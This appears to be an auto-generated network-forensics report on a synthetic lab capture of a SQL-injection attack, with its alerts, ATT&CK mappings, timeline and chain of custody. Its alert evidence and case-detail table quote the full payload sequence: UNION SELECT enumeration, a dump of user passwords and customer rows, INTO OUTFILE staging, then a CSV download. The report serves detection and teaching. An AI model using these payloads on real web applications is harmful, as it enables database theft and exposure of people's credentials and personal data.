# Case Library — case02_web_sqli

**Mode:** Case Library report (committed project evidence)  
**Generated:** 2026-12-18T15:20:29Z by `tools/forensics_app` (analysis schema 3)  
**Analyst:** kali  
**Evidence:** `case02.pcap` — SHA-256 `e7980e5a135355fe2535a7df9bebb7dfbf73805edafd51a011a3e0fa3d5823c9` (111,573 B)  
**Provenance:** Synthetic reconstruction generated with Scapy (private lab generator, not captured live)  
**Traffic window (UTC):** 2026-11-03 13:20:00.000Z → 2026-11-03 13:22:12.889Z (132.9 s)

This report was generated from one of the project's four sealed case captures. The pcap was re-analysed with the same engine used for live traffic and the results are cross-referenced with the committed case artifacts (Zeek, NetFlow, analyst timeline and case report).

## 1. Executive summary

Activity matching the following project case types was found:

- **CASE02 Web SQL injection & CSV exfiltration** — Detected (critical); rules WEB-001, WEB-002, WEB-003, WEB-004, WEB-005; ATT&CK T1190, T1074.001, T1048.003

- Packets: **203** (105.8 KB), flows: **3**, hosts: **2**
- Alerts: **5** — critical 2, high 1, medium 2, low 0
- Rules fired: WEB-001, WEB-002, WEB-003, WEB-004, WEB-005

> Sealed pcap integrity: OK (sidecar `cases/case02_web_sqli/raw/case02.pcap.sha256`).

## 2. Case classification

| Case | Type | Verdict | Score | Rules fired | ATT&CK |
|---|---|---|---:|---|---|
| case01 | SSH sessions / brute force | **Not observed** | 0 | — | T1110.001 |
| case02 | Web SQL injection & CSV exfiltration | **Detected** | 100 | WEB-001, WEB-002, WEB-003, WEB-004, WEB-005 | T1190, T1074.001, T1048.003 |
| case03 | DNS tunnelling (dnscat2) | **Not observed** | 0 | — | T1071.004, T1572, T1048 |
| case04 | C2 beaconing & large upload | **Not observed** | 0 | — | T1071.001, T1571, T1041 |

## 3. Findings and confidence

**Certain** = directly observed in packet fields and countable; **Likely** = strong pattern with one interpretive step; **Inferred** = consistent with the evidence but not provable from traffic alone (report/methodology.md §5).

| ID | Finding | ATT&CK | Rating | Evidence | Justification |
|---|---|---|---|---|---|
| OBS-01 | 203 packets in 3 reconstructed flows over 132.9 s | n/a | **Certain** | tshark field export of the sealed pcap; flows.csv | Counted directly from the capture; the pcap hash is recorded in the custody log. |
| OBS-02 | 10 of 17 HTTP requests contain SQL-injection syntax | T1190 | **Certain** | HTTP request URIs (http_requests.csv); alert WEB-001 | Injection strings are visible in cleartext request lines. |
| OBS-03 | 11 requests carry an offensive-tool User-Agent (sqlmap/1.7.11#stable (https://sqlmap.org), Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0) | T1595.002 | **Certain** | HTTP User-Agent header; alert WEB-002 | Header value is directly observed. |
| OBS-04 | 1 request(s) use SQL INTO OUTFILE | T1074.001 | **Certain** | Request URI; alert WEB-003 | The staging statement is directly visible. |
| OBS-05 | 1 file download(s) answered 2xx after injection | T1048.003 | **Certain** | HTTP response code/content-type; alert WEB-004 | Request and successful response are both in the capture. |
| INT-06 | Database contents were staged to a file and exfiltrated over HTTP | T1074.001, T1048.003 | **Likely** | Sequence OUTFILE → download in timeline.csv | Strong sequence, but server-side file contents/origin are not proven by traffic alone. |
| OBS-07 | 1 form submission(s) send password fields in cleartext | T1078, T1040 | **Certain** | urlencoded form keys; alert WEB-005 | Form keys are visible. |

## 4. Alerts (highest severity first)

| # | Severity | Rule | Title | Source → Target | ATT&CK | Hits | First seen (UTC) |
|---|---|---|---|---|---|---:|---|
| 4 | **CRITICAL** | WEB-003 | Data staging via SQL INTO OUTFILE | 192.168.56.10 → 192.168.56.30:80 | T1074.001 | 1 | 2026-11-03 13:21:42.067Z |
| 5 | **CRITICAL** | WEB-004 | Data exfiltration after SQL injection | 192.168.56.10 → 192.168.56.30:80 | T1048.003 | 1 | 2026-11-03 13:22:12.887Z |
| 3 | **HIGH** | WEB-001 | SQL injection attempt | 192.168.56.10 → 192.168.56.30:80 | T1190 | 10 | 2026-11-03 13:21:36.085Z |
| 1 | **MEDIUM** | WEB-005 | Cleartext credentials over HTTP | 192.168.56.10 → 192.168.56.30:80 | T1078, T1040 | 1 | 2026-11-03 13:20:04.205Z |
| 2 | **MEDIUM** | WEB-002 | Attack tool user agent | 192.168.56.10 → 192.168.56.30:80 | T1595.002 | 11 | 2026-11-03 13:21:35.455Z |

### Alert evidence

**#1 WEB-005 — Cleartext credentials over HTTP** (medium): POST with form fields 'username,password,Login' sent unencrypted.  
- `frame 12: POST /login.php`

**#2 WEB-002 — Attack tool user agent** (medium): User-Agent 'sqlmap/1.7.11#stable (https://sqlmap.org)' belongs to an offensive tool.  
- `frame 91: GET /vulnerabilities/sqli/?id=1' UNION SELECT 1,2-- -&Submit=Submit`
- `frame 101: GET /vulnerabilities/sqli/?id=1' UNION SELECT user(),database()-- -&Submit=Submit`
- `frame 111: GET /vulnerabilities/sqli/?id=1' UNION SELECT table_name,table_schema FROM informati`
- `frame 121: GET /vulnerabilities/sqli/?id=1' UNION SELECT column_name,2 FROM information_schema.`
- `frame 131: GET /vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -&Submit=Su`
- `frame 141: GET /vulnerabilities/sqli/?id=1' UNION SELECT id,CONCAT_WS(',',first_name,last_name,`

**#3 WEB-001 — SQL injection attempt** (high): Request URI contains SQL injection syntax.  
- `frame 91: /vulnerabilities/sqli/?id=1' UNION SELECT 1,2-- -&Submit=Submit`
- `frame 101: /vulnerabilities/sqli/?id=1' UNION SELECT user(),database()-- -&Submit=Submit`
- `frame 111: /vulnerabilities/sqli/?id=1' UNION SELECT table_name,table_schema FROM information_schema.tables WHERE table_s`
- `frame 121: /vulnerabilities/sqli/?id=1' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='cust`
- `frame 131: /vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -&Submit=Submit`
- `frame 141: /vulnerabilities/sqli/?id=1' UNION SELECT id,CONCAT_WS(',',first_name,last_name,email,phone,card_last4) FROM c`

**#4 WEB-003 — Data staging via SQL INTO OUTFILE** (critical): Injected query writes database rows to a file on the server.  
- `frame 141: /vulnerabilities/sqli/?id=1' UNION SELECT id,CONCAT_WS(',',first_name,last_name,email,phone,card_last4) FROM c`

**#5 WEB-004 — Data exfiltration after SQL injection** (critical): Server returned text/csv (28,370 B) for '/dump/customers.csv' to a client that performed SQL injection.  
- `frame 198: HTTP 200 text/csv`

## 5. Case detail

### CASE02 — Web SQL injection & CSV exfiltration

**Verdict:** Detected (score 100/100)  
**Rules fired:** WEB-001, WEB-002, WEB-003, WEB-004, WEB-005 of WEB-001, WEB-002, WEB-003, WEB-004, WEB-005  
**ATT&CK:** T1190, T1074.001, T1048.003

Indicators:

- 17 HTTP requests, 10 with SQL-injection syntax, 1 INTO OUTFILE, 1 file downloads, 11 scanner UA

17 HTTP requests — 10 SQL injection, 1 INTO OUTFILE, 1 file download(s) after injection, 11 with a scanner User-Agent, 1 cleartext credential form(s).

| Time (UTC) | Client | Method | URI | Status | Flags |
|---|---|---|---|---|---|
| 2026-11-03 13:20:04.205Z | 192.168.56.10 | POST | `/login.php` | 302 | creds |
| 2026-11-03 13:21:35.455Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1'&Submit=Submit` | 200 | scanner |
| 2026-11-03 13:21:36.085Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' OR '1'='1&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:36.655Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' ORDER BY 1-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:37.379Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' ORDER BY 2-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:38.240Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' ORDER BY 3-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:38.726Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT 1,2-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:39.342Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT user(),database()-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:40.199Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT table_name,table_schema FROM information_schema.tables WHERE table_schema='dvwa'-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:40.611Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT column_name,2 FROM information_schema.columns WHERE table_name='customers'-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:41.321Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT user,password FROM users-- -&Submit=Submit` | 200 | sqli, scanner |
| 2026-11-03 13:21:42.067Z | 192.168.56.10 | GET | `/vulnerabilities/sqli/?id=1' UNION SELECT id,CONCAT_WS(',',first_name,last_name,email,phone,card_last4) FROM customers INTO OUTFILE '/var/ww` | 200 | sqli, outfile, scanner |
| 2026-11-03 13:22:12.874Z | 192.168.56.10 | GET | `/dump/customers.csv` | 200 | exfil |

| User-Agent | Requests |
|---|---:|
| `sqlmap/1.7.11#stable (https://sqlmap.org)` | 11 |
| `Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0` | 5 |
| `curl/8.5.0` | 1 |

*Limits:* server-side effects (file actually written, rows returned) are inferred from responses, not from host evidence.

## 6. Traffic profile

| Protocol | Packets | Bytes |
|---|---:|---:|
| HTTP | 203 | 108,301 |

| Top talker (src → dst) | Bytes | Packets |
|---|---:|---:|
| 192.168.56.30 → 192.168.56.10 | 98,050 | 100 |
| 192.168.56.10 → 192.168.56.30 | 10,251 | 103 |

| Service | Packets |
|---|---:|
| tcp/80 | 203 |

| Connection state | Flows |
|---|---:|
| SF | 3 |

*Connection states are approximated from TCP flags (SF, S0, S1, REJ, RSTO, OTH); see `flows.csv`.*

## 7. Timeline of key events (UTC)

| Time (UTC) | Source | Destination | Event | Reference |
|---|---|---|---|---|
| 2026-11-03 13:20:00.000Z |  |  | First packet in capture | frame 1 |
| 2026-11-03 13:20:04.205Z | 192.168.56.10 | 192.168.56.30:80 | ALERT WEB-005 Cleartext credentials over HTTP (medium) | alert #1 |
| 2026-11-03 13:21:35.455Z | 192.168.56.10 | 192.168.56.30:80 | ALERT WEB-002 Attack tool user agent (medium) | alert #2 |
| 2026-11-03 13:21:36.085Z | 192.168.56.10 | 192.168.56.30:80 | First SQL-injection request: GET /vulnerabilities/sqli/?id=1' OR '1'='1&Submit=Submit | frame 57 |
| 2026-11-03 13:21:36.085Z | 192.168.56.10 | 192.168.56.30:80 | ALERT WEB-001 SQL injection attempt (high) | alert #3 |
| 2026-11-03 13:21:42.067Z | 192.168.56.10 | 192.168.56.30:80 | SQL INTO OUTFILE staging request: /vulnerabilities/sqli/?id=1' UNION SELECT id,CONCAT_WS(',',first_name,last_name,email,phon | frame 141 |
| 2026-11-03 13:21:42.067Z | 192.168.56.10 | 192.168.56.30:80 | ALERT WEB-003 Data staging via SQL INTO OUTFILE (critical) | alert #4 |
| 2026-11-03 13:22:12.887Z | 192.168.56.30 | 192.168.56.10 | File download /dump/customers.csv -> HTTP 200 text/csv (28,370 B) | frame 198 |
| 2026-11-03 13:22:12.887Z | 192.168.56.10 | 192.168.56.30:80 | ALERT WEB-004 Data exfiltration after SQL injection (critical) | alert #5 |
| 2026-11-03 13:22:12.889Z |  |  | Last packet in capture | frame 203 |

## 8. Cross-tool verification

Zeek (committed conn.log) vs tshark on the same pcap — Zeek flows: 3. Status: **CONFIRMED**.

| Metric | Zeek | tshark | Delta |
|---|---:|---:|---:|
| TCP/UDP packets | 203 | 203 | 0 |
| IP-layer bytes | 105,459 | 105,459 | 0 |

## 9. Committed case artifacts

The committed analysis of this case (Zeek, tshark, NetFlow, analyst timeline, chart) is in:

- Case folder: `cases/case02_web_sqli`
- Committed report: `cases/case02_web_sqli/report/report.md`
- Zeek logs: `cases/case02_web_sqli/zeek`
- NetFlow export: `cases/case02_web_sqli/netflow/export`
- Analyst timeline: `cases/case02_web_sqli/timeline/timeline.csv`
- Flows (Zeek): `cases/case02_web_sqli/flows`
- Excerpts: `cases/case02_web_sqli/excerpts`
- Chart: `cases/case02_web_sqli/viz/case02_web_sqli_timeline.png`

## 10. Chain of custody

| UTC | Action | Item | SHA-256 | By | Note |
|---|---|---|---|---|---|
| 2026-11-18T19:06:05Z | generated and sealed by Presenter | `case02.pcap` | `e7980e5a135355fe`… | kali | synthetic Scapy primary case; unchanged by the re-audit |
| 2026-11-18T19:12:04Z | Zeek + tshark + tcpdump analysis session | `case02.pcap` | `e7980e5a135355fe`… | kali | synthetic primary case |

## Appendix A — capinfos

```
File name:           /home/kali/Forensics-Final/cases/case02_web_sqli/raw/case02.pcap
File type:           pcap
File encapsulation:  ether
File timestamp precision:  microseconds (6)
Packet size limit:   file hdr: 65535 bytes
Number of packets:   203
File size:           111573 bytes
Data size:           108301 bytes
Capture duration:    132.889504 seconds
Earliest packet time: 2026-11-03 13:20:00.000000
Latest packet time:   2026-11-03 13:22:12.889504
Data byte rate:      814.97 bytes/sec
Data bit rate:       6519.76 bits/sec
Average packet size: 533.50 bytes
Average packet rate: 1.53 packets/sec
SHA256:              e7980e5a135355fe2535a7df9bebb7dfbf73805edafd51a011a3e0fa3d5823c9
SHA1:                7f8381226d9c5400a74a05a8d549ccb1c13ec7c2
Strict time order:   True
Number of interfaces in file: 1
Interface #0 info:
                     Encapsulation = Ethernet (1 - ether)
                     Capture length = 65535
                     Time precision = microseconds (6)
                     Time ticks per second = 1000000
                     Number of stat entries = 0
                     Number of packets = 203
```

## Limits

All times are UTC. Findings are derived from packet metadata and cleartext fields only. Encrypted payloads (SSH, TLS, dnscat2), host-side outcomes and operator intent are not claimed. Real-time alerts are triage leads; the rating column states how strongly each finding is supported.

## Files in this bundle

`REPORT.md`, `confidence_matrix.md`, `case_*.md`, `timeline.csv`, `alerts.csv`, `flows.csv`, `http_requests.csv`, `dns_queries.csv`, `iocs.csv`, `summary.json`, `SHA256SUMS.txt`.

